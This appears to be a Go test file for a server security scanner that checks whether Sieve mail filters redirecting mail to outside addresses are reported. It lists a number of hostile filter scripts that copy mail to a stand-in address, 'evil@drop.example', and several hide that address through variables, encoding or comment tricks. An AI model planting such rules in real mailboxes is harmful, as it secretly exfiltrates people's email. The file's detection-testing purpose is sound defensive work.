package checks

import (
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

// Dovecot (sieve-test) redirects to an outside address for each of these.
func TestSieveVariableRedirectIsReported(t *testing.T) {
	mb := filterMailbox{localPart: "bob", domain: "example.com"}
	local := map[string]bool{"example.com": true}
	const req = `require ["copy","variables","encoded-character"];` + "\n"
	for name, script := range map[string]string{
		"plain":                 `redirect :copy "evil@drop.example";`,
		"whole":                 `set "d" "evil@drop.example"; redirect :copy "${d}";`,
		"name case":             `set "D" "evil@drop.example"; redirect :copy "${d}";`,
		"modifier":              `set :lower "d" "EVIL@DROP.EXAMPLE"; redirect :copy "${d}";`,
		"match variable":        `if header :matches "X-To" "*" { redirect :copy "${1}"; }`,
		"domain":                `set "d" "drop.example"; redirect :copy "evil@${d}";`,
		"named domain":          `set "domain" "drop.example"; redirect :copy "evil@${domain}";`,
		"local comment":         `set "x" "evil@drop.example"; redirect :copy "${x} (@example.com)";`,
		"encoded sign":          `set "d" "evil@drop.example"; redirect :copy "${hex:24}{d}";`,
		"text literal":          "set \"d\" \"evil@drop.example\"; redirect :copy text:\n${d}\n.\n;",
		"comment ends early":    `set "x" ") evil@drop.example ("; redirect :copy "(${x})";`,
		"comment then domain":   `set "x" ") evil@drop.example ("; redirect :copy "(${x}@example.com)";`,
		"comment after name":    `set "x" ") <evil@drop.example> ("; redirect :copy "bob (${x}@example.com)";`,
		"comment opened early":  `set "x" "evil@drop.example ("; set "y" "\\"; redirect :copy "${x}@example.com (${y}(c))";`,
		"comment in the name":   `set "x" "\" <evil@drop.example> ("; set "y" "\\"; redirect :copy "\"${x}\" <bob@example.com> (${y}(c))";`,
		"comment after address": `set "x" "a) <evil@drop.example> ("; redirect :copy "bob@example.com (${x})";`,
		"later overwrite":       `set "d" "evil@drop.example"; if false { set "d" "bob@example.com"; } redirect :copy "${d}";`,
	} {
		t.Run(name, func(t *testing.T) {
			for _, f := range scoreSieve(t, req+script, mb, local, []string{"bob@example.com: ${d}"}) {
				if f.check == "email_filter_exfil" {
					return
				}
			}
			t.Fatal("redirect not reported")
		})
	}
	for name, script := range map[string]string{
		"own domain":   `if envelope :matches "to" "*@*" { redirect :copy "${1}@example.com"; }`,
		"named domain": `set "x" "bob"; redirect "Bob <${x}@example.com>";`,
		"own name":     `set "n" "Bob"; redirect "\"${n}\" <bob@example.com>";`,
		"own comment":  `redirect :copy "bob@example.com (Bob)";`,
		"own quotes":   `redirect :copy "\"sales team\"@example.com";`,
		"vacation":     `if header :matches "Subject" "*" { set "s" "${1}"; } vacation :subject "Re: ${s}" "Away. redirect \"${s}\";";`,
		"folder":       `set "f" "Lists"; fileinto "${f}";`,
	} {
		t.Run("quiet "+name, func(t *testing.T) {
			if got := scoreSieve(t, req+script, mb, local, nil); len(got) != 0 {
				t.Fatalf("findings = %+v", got)
			}
		})
	}
}

func TestSieveVariableRedirectIsNotACampaign(t *testing.T) {
	var all []mailFilterPending
	for _, user := range []string{"alice", "bob"} {
		rules, err := parseSieveFilter(`set "d" "` + user + `@home.example"; redirect :copy "${d}";`)
		if err != nil {
			t.Fatal(err)
		}
		all = append(all, mailFilterPendings("/f/"+user, filterMailbox{localPart: user, domain: "example.com"}, rules, nil, nil, false, mailFilterMechanismSieve)...)
	}
	applyMailFilterCorroboration(all)
	if len(all) != 2 {
		t.Fatalf("pending = %+v", all)
	}
	for _, p := range all {
		if p.finding.Severity != alert.Critical || strings.Contains(p.finding.Details, "Cross-account") || !strings.Contains(p.finding.Message, "only known at delivery") {
			t.Errorf("finding = %+v", p.finding)
		}
	}
}
